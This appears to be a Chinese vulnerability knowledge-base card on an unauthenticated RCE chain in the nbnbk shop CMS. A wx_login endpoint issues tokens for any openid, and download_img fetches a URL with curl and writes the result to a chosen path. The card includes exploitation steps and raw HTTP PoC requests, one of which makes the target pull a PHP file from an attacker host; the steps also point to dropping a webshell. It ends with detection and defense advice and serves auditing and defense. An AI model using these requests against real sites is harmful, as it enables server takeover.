---
id: web-php-rce-nbnbk-download-img-curl-fopen-webshell
title: nbnbk 商城 download_img：url 交 curl_exec、path 交 fopen(...,"a") 直写，凭 wx_login token 把远程 PHP 落到 Web 目录 getshell
type: scenario
domain: web
path: web/php/rce
technique: nbnbk-download-img-curl-fopen-arbitrary-write
aliases:
- nbnbk download_img 写马
- curl+fopen 任意文件写入
- 商城 CMS 远程文件上传
- download_img path 可控
tags:
- php
- thinkphp
- cms
- file-write
- webshell
- ssrf
- curl
- fopen
- rce
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:07:03+08:00'
  notes: 已对照原文与32张图核对：download_img 的 curl_init/CURLOPT_URL(=$url)/RETURNTRANSFER/CONNECTTIMEOUT/curl_exec→fopen($path,"a")→fwrite 源码（图01/02）与卡一致；无 token 时返回 Token错误（图03），用 wx_login 的 token 请求 url=http://127.0.0.1:8099/index.php&path=info.php 返回 200（图18），访问 info.php 得到 PHP 7.4.21 phpinfo（图19），写入+解析均打通。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

nbnbk 商城 `application/api/controller/User.php` 的 `download_img($url,$path)` 先用攻击者可控的 `url` 执行 `curl_exec` 取回内容，再 `fopen($path,'a')` + `fwrite` 写到攻击者可控的 `path`；接口只要求一个 access_token，而该 token 可由 `wx_login` 仅凭任意 openid 未授权取得。攻击者让目标从自己的 HTTP 服务下载 `<?php phpinfo();` 并写入 `info.php`，访问即执行，构成「未授权登录 → SSRF/远程拉取 → 任意文件写入 → RCE」。

## 原理

- **代码形态**：`download_img($url, $path)` 中 `$ch=curl_init(); curl_setopt($ch, CURLOPT_URL, $url); curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1); curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30); $file=curl_exec($ch); curl_close($ch); $resource=fopen($path,'a'); fwrite($resource,$file); fclose($resource);`。`url` 与 `path` 都来自请求参数（`api/User/download_img`），无协议、域名、路径、扩展名校验。
- **写文件能力**：`path` 相对 Web 入口目录解析（文章 `path=info.php` 落到 `nbnbk:8888/info.php`），也可用 `../` 或绝对路径（受进程权限限制）；`'a'` 追加模式不影响新文件写入。写入内容完全由 `url` 的响应决定，等于「任意内容任意路径写」。
- **认证链**：`download_img` 需要 `access_token`，但 `POST /api/login/wx_login` 接受任意 openid 并签发合法 token（见 [[web-generic-auth-nbnbk-wx-login-openid-token-issue]]），因此实际是未授权可利用。
- **为什么成立**：把「下载远程图片」实现成 curl + fopen，却没有限制 url 协议/回源地址与 path 目标目录；token 机制又建立在不可信 openid 上，两层控制都失守。
- **顺带 SSRF**：curl 会请求任意内网 URL；虽然响应被写入文件而不是直接回显，但可通过写入路径读取（若写到 Web 可访问文件）或结合报错判断内部服务。

## 触发条件

- 目标为 nbnbk 商城（ThinkPHP 5.0.24），`/api/User/download_img` 可访问；
- 能取得 access_token（`wx_login` 可用，或已有任意低权账号）；
- Web 进程对目标写入路径有权限；
- 攻击机可被目标访问（用于提供 payload 文件）。

## 利用步骤

1. 调 `wx_login` 获取 token（`openid=1&unionid=1&sex=1&head_img=1&nickname=1`）。
2. 在攻击机放置 `index.php` 内容 `<?php phpinfo();`，起 HTTP 服务（如 `python -m http.server 8099`）。
3. POST 到 `/api/User/download_img`：`access_token=<token>&url=http://攻击机:8099/index.php&path=info.php`，响应 200。
4. 访问 `http://target/info.php`，PHP 执行即成功；替换为 WebShell 内容 getshell。若根目录不可写，改用 `path=uploads/xxx.php`（上传目录通常可写且可解析）。

## PoC

```http
POST /api/login/wx_login HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Connection: close

openid=1&unionid=1&sex=1&head_img=1&nickname=1
```

```http
POST /api/User/download_img HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 95
Connection: close

access_token=<上一步 token>&url=http://<攻击机>:8099/index.php&path=info.php
```

文章实测响应 200，访问 `http://target/info.php` 显示 PHP 7.4.21 phpinfo。

## 变体与关联

- **token 来源漏洞**：见 [[web-generic-auth-nbnbk-wx-login-openid-token-issue]]；若目标已有可用 token 也可直接利用。
- **同站未授权 SSRF/文件读取**：`getFileBinary` 的 `file_get_contents($_REQUEST['url'])` 与 `curl_upload_image` 的盲 SSRF 见 [[web-generic-ssrf-nbnbk-getfilebinary-curl-upload]]。
- **通用模式**：`curl_exec` + `fopen/fwrite` 的「远程图片下载」在 CMS 中常见，审计关注 url 协议与 path 目录/扩展名双可控。

## 检测与防御

- 下载功能限制协议为 http/https、限制回源域名/IP（防内网 SSRF），并用固定安全目录 + 服务端生成文件名与扩展名白名单；
- 禁止写入 Web 可执行目录，下载目录设置为不可解析 PHP；对 `path` 做 `realpath` 前缀校验；
- 第三方登录按 code 换 openid，不信任客户端 openid；token 绑定与限速；
- 监控 Web 目录新增文件、出站 HTTP 请求与对 `download_img` 的异常调用。
